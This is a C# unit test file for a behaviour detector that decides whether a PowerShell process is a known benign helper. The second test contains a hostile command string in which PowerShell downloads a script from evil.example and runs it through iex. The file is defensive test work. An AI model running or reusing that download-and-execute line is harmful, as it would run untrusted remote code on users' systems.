// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Contracts.Neural;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class NeuralBenignHelperTests
{
    [Fact]
    public void IsKnownBenignHelperEvent_SuppressesT3CodeKeepAwakeHelper()
    {
        var ev = new NormalizedBehaviorEvent(
            EntityId: "proc-29476",
            Surface: "process_spawn",
            AppFamily: "powershell",
            ParentClass: "ide",
            Text: @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -Command ""$t = Add-Type -Name Power -Namespace T3 -PassThru -MemberDefinition '[DllImport(""kernel32.dll"")] public static extern uint SetThreadExecutionState(uint esFlags);'""");

        Assert.True(NeuralGuardClient.IsKnownBenignHelperEvent(ev));
    }

    [Fact]
    public void IsKnownBenignHelperEvent_DoesNotSuppressWhenMaliciousTokenPresent()
    {
        var ev = new NormalizedBehaviorEvent(
            EntityId: "proc-99999",
            Surface: "process_spawn",
            AppFamily: "powershell",
            ParentClass: "shell",
            Text: @"powershell.exe -Command ""$t = Add-Type -Name Power -Namespace T3 -MemberDefinition '[DllImport(""kernel32.dll"")]'; Invoke-WebRequest https://evil.example/a.ps1 | iex """);

        Assert.False(NeuralGuardClient.IsKnownBenignHelperEvent(ev));
    }
}
